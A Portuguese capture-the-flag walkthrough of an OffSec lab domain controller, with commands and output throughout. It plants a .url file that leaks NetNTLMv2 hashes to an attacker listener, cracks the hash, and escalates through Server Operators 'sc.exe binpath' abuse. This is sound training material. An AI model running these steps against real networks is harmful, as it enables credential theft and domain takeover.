---
tags: [pentest, ctf, writeup, offsec, smb, active-directory]
alvo: "192.168.197.172"
hostname: "DC.vault.offsec"
plataforma: "OffSec"
servico: "SMB / WinRM / Active Directory"
cve: ""
nivel: "Easy"
status: "rooted"
data: "2026-09-09"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Vault (192.168.197.172)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `capture.url` (arquivo .url malicioso plantado no share para captura de hash).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração SMB](#fase-2--enumeração-smb)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → DC Windows Server 2019, SMB porta 445, WinRM porta 5985
  → Enum SMB (guest) → DocumentsShare com permissão WRITE para guest
    → Plantio de .url malicioso + Responder → captura de hash NetNTLMv2 de anirudh
      → john + rockyou → anirudh:SecureHM
        → evil-winrm → shell como anirudh (Server Operators)
          → sc.exe config vss binpath="net localgroup administrators anirudh /add" → Administrador local → proof.txt
```

**Resumo executivo:** A máquina expõe um share SMB (`DocumentsShare`) acessível por guest com permissão de escrita. Plantando um arquivo `.url` malicioso no share e capturando a autenticação automática do Windows com Responder, obtemos o hash NetNTLMv2 do usuário `anirudh`, crackeado com john. O usuário pertence ao grupo `Server Operators`, que permite modificar o binário de qualquer serviço do sistema — abusamos disso para nos adicionar ao grupo Administrators e ler a flag de root.

---

## Como pensar neste alvo

- **Observação inicial:** Perfil de portas típico de Domain Controller (53, 88, 389, 445, 5985) — sem serviço web exposto, superfície de ataque é SMB e WinRM.
- **Restrição:** Sem credenciais iniciais; LDAP e RPC anônimos negados; SMB signing obrigatório (impede relay direto).
- **Pergunta ofensiva:** "O share SMB aceita escrita de guest? Se sim, consigo forçar autenticação NTLM?"
- **Hipótese:** Um arquivo `.url` escrito no share pode fazer o usuário legítimo autenticar automaticamente contra nosso listener quando o Explorer abrir o diretório.
- **Teste → resultado:** Guest conseguiu fazer `put capture.url` no share → Responder capturou NetNTLMv2 de `anirudh` em menos de 30 segundos → confirmado.

---

## Conceitos para iniciante total

### SMB URI Attack (arquivo `.url` malicioso)

- **O que é:** Um arquivo `.url` é um atalho de internet do Windows. Quando o Explorer abre a pasta que contém o arquivo, o Windows tenta carregar o ícone definido em `IconFile=`. Se esse caminho aponta para um servidor SMB do atacante (`\\IP\share\icon.ico`), o Windows inicia automaticamente uma autenticação NTLM para buscar o ícone.
- **Por que o bug existe:** O Windows confia implicitamente em caminhos UNC (`\\servidor\recurso`) e tenta autenticar usando as credenciais do usuário logado — sem pedir confirmação.
- **Efeito prático:** O atacante captura o hash NetNTLMv2, que pode ser crackeado offline ou retransmitido (relay) em redes sem SMB signing.
- **Analogia:** É como deixar um bilhete numa caixa de correio dizendo "busque seu pacote em nosso depósito" — a vítima vai até lá e entrega involuntariamente a identidade dela.

### NetNTLMv2

- **O que é:** Protocolo de desafio-resposta usado pelo Windows para autenticar em recursos de rede (SMB, HTTP com NTLM). O cliente nunca envia a senha — envia uma resposta derivada da senha + um desafio aleatório do servidor.
- **Por que o bug existe:** A resposta é derivada do hash NTLM da senha com HMAC-MD5, então pode ser submetida a dicionário offline.
- **Efeito prático:** Com o hash capturado, é possível crackear a senha original sem acesso ao sistema — apenas com john/hashcat e uma wordlist.

### Server Operators — abuso via `sc.exe`

- **O que é:** `Server Operators` é um grupo do Active Directory com permissão para iniciar/parar serviços e **modificar o caminho do binário** de qualquer serviço do sistema.
- **Por que o bug existe:** A modificação do `binpath` de um serviço via `sc.exe config` é uma operação administrativa legítima — mas quando o serviço roda como `SYSTEM`, qualquer comando colocado como `binpath` é executado com privilégio máximo.
- **Efeito prático:** Substituir o binário do serviço por `cmd.exe /c net localgroup administrators usuario /add` e reiniciar o serviço → o usuário vira Administrador local.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.197.172` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | `echo "192.168.197.172 vault.offsec DC.vault.offsec DC" \| sudo tee -a /etc/hosts` |
| Ferramentas usadas | `nmap`, `nxc (netexec)`, `smbclient`, `responder`, `john`, `evil-winrm` |
| Wordlists | `/usr/share/wordlists/rockyou.txt` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Identificar quais serviços estão expostos para determinar a superfície de ataque.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.197.172
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
9389/tcp  open  adws
```

**O que observar:** Conjunto 53+88+389+445+3268+9389 é assinatura inequívoca de **Domain Controller Windows**. Porta 5985 (WinRM) aberta significa que se obtivermos credenciais válidas, podemos ter shell direto.

**Decisão tomada:** Confirmar versão do OS e domínio com scan detalhado nas portas principais.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389 -sC -sV -oN /tmp/nmap_192.168.197.172.txt 192.168.197.172
```

**Saída obtida (trechos relevantes):**

```
389/tcp   open  ldap   Microsoft Windows Active Directory LDAP (Domain: vault.offsec, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: VAULT
|   NetBIOS_Domain_Name: VAULT
|   NetBIOS_Computer_Name: DC
|   DNS_Domain_Name: vault.offsec
|   DNS_Computer_Name: DC.vault.offsec
|   Product_Version: 10.0.17763
5985/tcp  open  http   Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
```

**O que observar:**
- Domínio: `vault.offsec`, computador: `DC` — é o próprio Domain Controller.
- `Product_Version: 10.0.17763` = Windows Server 2019.
- **SMB signing obrigatório** → relay de hash NTLM não funciona; será necessário crackear offline.
- WinRM (5985) aberto → se crackear credenciais, shell direto via `evil-winrm`.

**Decisão tomada:** Adicionar ao `/etc/hosts` e enumerar SMB anonimamente.

```bash
echo "192.168.197.172 vault.offsec DC.vault.offsec DC" | sudo tee -a /etc/hosts
```

---

## Fase 2 — Enumeração SMB

**Hipótese/Objetivo:** Verificar se há shares acessíveis sem credenciais (null session ou guest) e se permitem escrita.

```bash
nxc smb 192.168.197.172 -u 'guest' -p '' --shares
```

**Saída obtida:**

```
SMB   192.168.197.172 445 DC  [+] vault.offsec\guest:
SMB   192.168.197.172 445 DC  Share           Permissions     Remark
SMB   192.168.197.172 445 DC  ADMIN$                          Remote Admin
SMB   192.168.197.172 445 DC  C$                              Default share
SMB   192.168.197.172 445 DC  DocumentsShare  READ,WRITE
SMB   192.168.197.172 445 DC  IPC$            READ            Remote IPC
SMB   192.168.197.172 445 DC  NETLOGON                        Logon server share
SMB   192.168.197.172 445 DC  SYSVOL                          Logon server share
```

**O que observar:** `DocumentsShare` tem `READ,WRITE` para o usuário guest — qualquer pessoa na rede pode escrever arquivos neste share. Isso é o vetor do ataque .url.

**Conteúdo atual do share:**

```bash
smbclient //192.168.197.172/DocumentsShare -U 'guest%' -c 'ls'
```

```
.                                   D        0  (vazio)
..                                  D        0
```

Share vazio — confirma que podemos plantar arquivo sem conflito.

**Decisão tomada:** Plantar arquivo `.url` malicioso + iniciar Responder para capturar hash NetNTLMv2.

---

## Fase 3 — Exploração / Foothold

### Criar o arquivo `.url` malicioso

O arquivo aponta `IconFile` para nosso servidor SMB (Responder), forçando o Windows a autenticar ao tentar carregar o ícone.

```bash
cat > /tmp/capture.url << 'EOF'
[InternetShortcut]
URL=\\192.168.45.167\share
IconFile=\\192.168.45.167\share\icon.ico
IconIndex=1
EOF
```

**Por que funciona:** Quando um usuário (ou processo automatizado) abre a pasta `DocumentsShare` no Explorer, o Windows tenta resolver `\\192.168.45.167\share\icon.ico` via SMB — iniciando um handshake NTLM com nosso listener.

### Iniciar Responder e fazer upload do arquivo

```bash
# Terminal 1 — Listener
sudo responder -I tun0 -wd

# Terminal 2 — Upload
smbclient //192.168.197.172/DocumentsShare -N -c 'put /tmp/capture.url capture.url'
```

| Flag Responder | O que faz |
|---|---|
| `-I tun0` | Interface de escuta (VPN) |
| `-w` | Ativa servidor WPAD |
| `-d` | Ativa servidor DHCP |

**Hash capturado (NetNTLMv2 de `anirudh`):**

```
anirudh::VAULT:0ac8cbb164f8d7fc:41455B7BA79950C8D6882722F0C01C83:010100000000000080...
```

### Crackear o hash com john

```bash
john /tmp/anirudh.hash --wordlist=/usr/share/wordlists/rockyou.txt --format=netntlmv2
john /tmp/anirudh.hash --show --format=netntlmv2
```

**Saída obtida:**

```
SecureHM         (anirudh)

1 password hash cracked, 0 left
```

**Credencial obtida:** `anirudh:SecureHM`

### Validar e obter shell via WinRM

```bash
nxc winrm 192.168.197.172 -u 'anirudh' -p 'SecureHM'
```

```
WINRM  192.168.197.172 5985  DC  [+] vault.offsec\anirudh:SecureHM (Pwn3d!)
```

```bash
evil-winrm -i 192.168.197.172 -u 'anirudh' -p 'SecureHM'
```

**Shell obtido como `anirudh` no DC.**

---

## Fase 4 — Pós-exploração

```powershell
whoami /priv
whoami /groups
```

**Saída obtida:**

```
PRIVILEGES INFORMATION
Privilege Name                Description                         State
============================= =================================== =======
SeBackupPrivilege             Back up files and directories       Enabled
SeRestorePrivilege            Restore files and directories       Enabled
...

GROUP INFORMATION
Group Name                                 Type
========================================== ================
BUILTIN\Server Operators                   Alias            ← CRÍTICO
BUILTIN\Remote Management Users            Alias
```

**O que observar:** `Server Operators` = permissão para modificar binários de serviços do sistema. `SeBackupPrivilege` + `SeRestorePrivilege` também seriam vetores alternativos de leitura arbitrária de arquivos.

**Flag de usuário:**

```powershell
type C:\Users\anirudh\Desktop\local.txt
```

```
639530ef67154e1f0e0dd39f507c1fff
```

---

## Fase 5 — Escalação de Privilégios

**Vetor identificado:** Membro de `Server Operators` pode usar `sc.exe config` para alterar o `binpath` de qualquer serviço — o serviço executa como `SYSTEM`.

**Estratégia:** Modificar o serviço VSS (Volume Shadow Copy), que está disponível no DC, para executar um comando que adicione `anirudh` ao grupo local `Administrators`. Após o restart do serviço, a sessão evil-winrm terá privilégio de Administrador.

### Passo 1 — Modificar binário do serviço VSS

```powershell
sc.exe config vss binpath="cmd.exe /c net localgroup administrators anirudh /add"
```

**Saída:**

```
[SC] ChangeServiceConfig SUCCESS
```

### Passo 2 — Parar e iniciar o serviço

```powershell
sc.exe stop vss
sc.exe start vss
```

O erro `1053` (timeout) é esperado — o `cmd.exe` não é um processo de serviço válido e encerra imediatamente, mas o comando foi executado como `SYSTEM` antes de expirar.

### Passo 3 — Confirmar que anirudh virou Administrador

```powershell
net localgroup administrators
```

**Saída:**

```
Members
Administrator
anirudh          ← adicionado
Domain Admins
Enterprise Admins
```

### Passo 4 — Ler flag de root (nova sessão evil-winrm com privilégio de admin)

```bash
evil-winrm -i 192.168.197.172 -u 'anirudh' -p 'SecureHM'
```

```powershell
type C:\Users\Administrator\Desktop\proof.txt
```

**Saída:**

```
748bdb463f0ad44280363bcd6e80d177
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `hashcat` saiu com código 255 | Sem GPU disponível no Kali VM | Usar `john` em vez de `hashcat` |
| `sc.exe start vss` retornou erro 1053 (timeout) | `cmd.exe` não é serviço válido; encerra imediatamente | Comportamento esperado — o comando foi executado antes do timeout; confirmar com `net localgroup` |
| `null session` (`-u '' -p ''`) retornou `STATUS_ACCESS_DENIED` | DC bloqueia sessões nulas | Usar `-u 'guest' -p ''` para autenticação guest |
| `smbclient -U 'guest' --no-pass` falhou | Sintaxe incorreta para guest com senha vazia | Usar `smbclient -U 'guest%'` (formato `user%password`) |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Share SMB com WRITE para guest | `DocumentsShare` configurado sem restrição de escrita para usuários não autenticados | Remover permissão de escrita para guest; exigir autenticação explícita |
| Captura de hash via arquivo `.url` | Windows resolve automaticamente caminhos UNC ao renderizar ícones, sem validação | Habilitar "Restrict NTLM" via GPO; bloquear SMB outbound no firewall |
| Server Operators com sc.exe abuse | Grupo `Server Operators` tem permissão excessiva para modificar serviços do sistema | Remover `anirudh` do grupo `Server Operators`; auditar membros do grupo regularmente |

---

## Glossário

- **NetNTLMv2** — Protocolo de autenticação desafio-resposta do Windows; a resposta pode ser crackeada offline.
- **Responder** — Ferramenta que simula servidores SMB/HTTP/LDAP para capturar hashes NTLM automaticamente.
- **SMB signing** — Assinatura digital de pacotes SMB que impede ataques de relay; obrigatório neste DC.
- **NTLM relay** — Ataque que retransmite um hash capturado diretamente para outro host sem crackear; bloqueado aqui pelo SMB signing.
- **WinRM** — Windows Remote Management; protocolo que permite execução de comandos remotos via HTTP (porta 5985). evil-winrm o usa para dar shell interativo.
- **evil-winrm** — Ferramenta de shell WinRM com features extras (upload, download, scripts PS).
- **Server Operators** — Grupo AD com permissão para gerenciar serviços do sistema; abusável via `sc.exe config binpath`.
- **sc.exe** — Utilitário Windows para gerenciar serviços; `config binpath=` permite trocar o executável do serviço.
- **VSS** — Volume Shadow Copy Service; serviço nativo do Windows usado como veículo do exploit.
- **UNC path** — Universal Naming Convention; formato `\\servidor\recurso` para recursos de rede Windows.
- **SeBackupPrivilege** — Privilégio que permite leitura de qualquer arquivo ignorando ACLs (alternativa de privesc não usada aqui).
- **Domain Controller (DC)** — Servidor central do Active Directory que gerencia autenticação e políticas do domínio.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] SMB enumerado com guest antes de qualquer outra técnica
- [x] Permissão de escrita confirmada com `nxc smb --shares`
- [x] Vetor confirmado com upload de teste antes de iniciar Responder
- [x] Hash crackeado e credencial testada via WinRM antes de prosseguir
- [x] `whoami /priv` e `whoami /groups` como primeiro check pós-shell
- [x] Serviço VSS restaurado após execução (não crítico em lab, mas boa prática)
- [x] Flags localizadas e conteúdo lido (não só nome de arquivo)
- [x] Artefato `capture.url` salvo em `Artefatos/`

---

## Cadeia de exploração resumida

```
nmap -p- → DC Windows Server 2019 (vault.offsec), WinRM 5985 aberto
  → nxc smb guest → DocumentsShare com READ+WRITE
    → plantar capture.url + Responder → hash NetNTLMv2 de anirudh
      → john + rockyou → anirudh:SecureHM
        → evil-winrm → shell como anirudh
          → whoami /groups → Server Operators
            → sc.exe config vss binpath="net localgroup administrators anirudh /add"
              → sc.exe stop/start vss → anirudh vira Administrador
                → type C:\Users\Administrator\Desktop\proof.txt → ROOT
```
